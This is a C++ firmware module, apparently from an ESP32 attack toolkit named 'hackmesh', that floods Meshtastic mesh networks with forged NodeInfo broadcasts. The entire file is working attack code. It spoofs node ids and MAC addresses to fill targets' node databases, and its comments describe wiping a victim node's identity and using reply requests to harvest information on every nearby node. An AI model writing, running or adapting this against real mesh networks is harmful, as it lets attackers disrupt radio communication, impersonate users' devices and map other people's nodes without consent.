#include "node_blast.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "config.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshpkt.h"

namespace hm {

static NodeBlast *s_inst = nullptr;  // singleton for nodeBlastRunning()

void NodeBlast::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;

  // Tool as a bus participant: receive CONTROL signals (e.g. END -> stop).
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("node-blast: stopped by CONTROL/END");
    }
  });

  // The route just funnels the protobuf body to the loop task; applyCmd() runs
  // there (single-threaded with tick(), so no locking on tool state).
  api.post("/api/tools/node-blast", [](Req &req, Res &res) {
    controlPostBody(CMD_NODEBLAST, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void NodeBlast::applyCmd(const uint8_t *data, size_t len) {
  static hackmesh_NodeBlast cmd;  // ~2.6 KB — off the loop-task stack (loop task is single-threaded)
  cmd = hackmesh_NodeBlast_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_NodeBlast_fields, &cmd)) {
    logf("node-blast: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("node-blast: stop");
    return;
  }
  nameCount_ = cmd.names_count > MAX_NAMES ? MAX_NAMES : cmd.names_count;
  for (int i = 0; i < nameCount_; i++)
    strlcpy(names_[i], cmd.names[i], sizeof(names_[i]));
  if (nameCount_ == 0) {  // fall back to a single default name
    strlcpy(names_[0], "hackmesh", sizeof(names_[0]));
    nameCount_ = 1;
  }
  strlcpy(shortName_, cmd.short_name[0] ? cmd.short_name : "HAX", sizeof(shortName_));
  randomFrom_ = (cmd.from == 0);  // pinned 'from' => deterministic ids; else random per frame
  baseFrom_ = cmd.from;
  count_ = cmd.count;
  interval_ = cmd.interval_ms ? (int)cmd.interval_ms : 500;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  wantResponse_ = cmd.want_response;
  nameIdx_ = 0;
  active_ = true;
  last_ = 0;
  logf("node-blast: start base=0x%08x names=%d count=%d interval=%d wantResp=%d",
       baseFrom_, nameCount_, count_, interval_, wantResponse_);
}

void NodeBlast::tick() {
  if (!active_ || !bus_ || nameCount_ == 0) return;
  uint32_t now = millis();
  if (now - last_ < (uint32_t)interval_) return;
  last_ = now;
  // Pinned base 'from' => stable per-name ids (baseFrom_ + index); otherwise a
  // fresh random node id every frame, so the target's NodeDB fills with distinct
  // spoofed nodes rather than one id updated over and over.
  // high bit set so a random id is never 0 (node-num 0 is invalid -> dropped).
  uint32_t from = randomFrom_ ? (esp_random() | 0x80000000u) : (baseFrom_ + nameIdx_);
  blastOne(names_[nameIdx_], from);
  nameIdx_ = (nameIdx_ + 1) % nameCount_;
  if (count_ > 0 && --count_ == 0) active_ = false;
}

void NodeBlast::blastOne(const char *longName, uint32_t from) {
  // 1) craft User (nanopb, bounded). A random macaddr = the foreign-MAC lever
  // that proves spoofing (and, aimed at a victim id, drives the identity wipe).
  hackmesh_MeshUser user = hackmesh_MeshUser_init_zero;
  snprintf(user.id, sizeof(user.id), "!%08x", from);
  strlcpy(user.long_name, longName, sizeof(user.long_name));
  strlcpy(user.short_name, shortName_, sizeof(user.short_name));
  uint32_t r1 = esp_random(), r2 = esp_random();
  user.macaddr.size = 6;
  memcpy(user.macaddr.bytes, &r1, 4);
  memcpy(user.macaddr.bytes + 4, &r2, 2);
  user.hw_model = 43;  // HELTEC_V3 — must be a real model; UNSET(0) nodes are
                       // treated as incomplete placeholders and hidden from the list

  uint8_t userBuf[96];
  pb_ostream_t uos = pb_ostream_from_buffer(userBuf, sizeof(userBuf));
  if (!pb_encode(&uos, hackmesh_MeshUser_fields, &user)) return;

  // 2) wrap in Data{portnum=NODEINFO_APP, payload=User} and send. want_response
  //    makes real nodes answer with their OWN NodeInfo (Meshtastic NodeInfoModule
  //    replies to a request) — turns the blast into an active harvest that
  //    provokes the mesh to reveal every node in earshot.
  MeshSendOpts o;
  o.to = 0xFFFFFFFFu;  // broadcast
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 4;  // NODEINFO_APP
  o.payload = userBuf;
  o.payloadLen = uos.bytes_written;
  o.wantResponse = wantResponse_;
  meshSendPacket(bus_, o);
}

bool nodeBlastRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
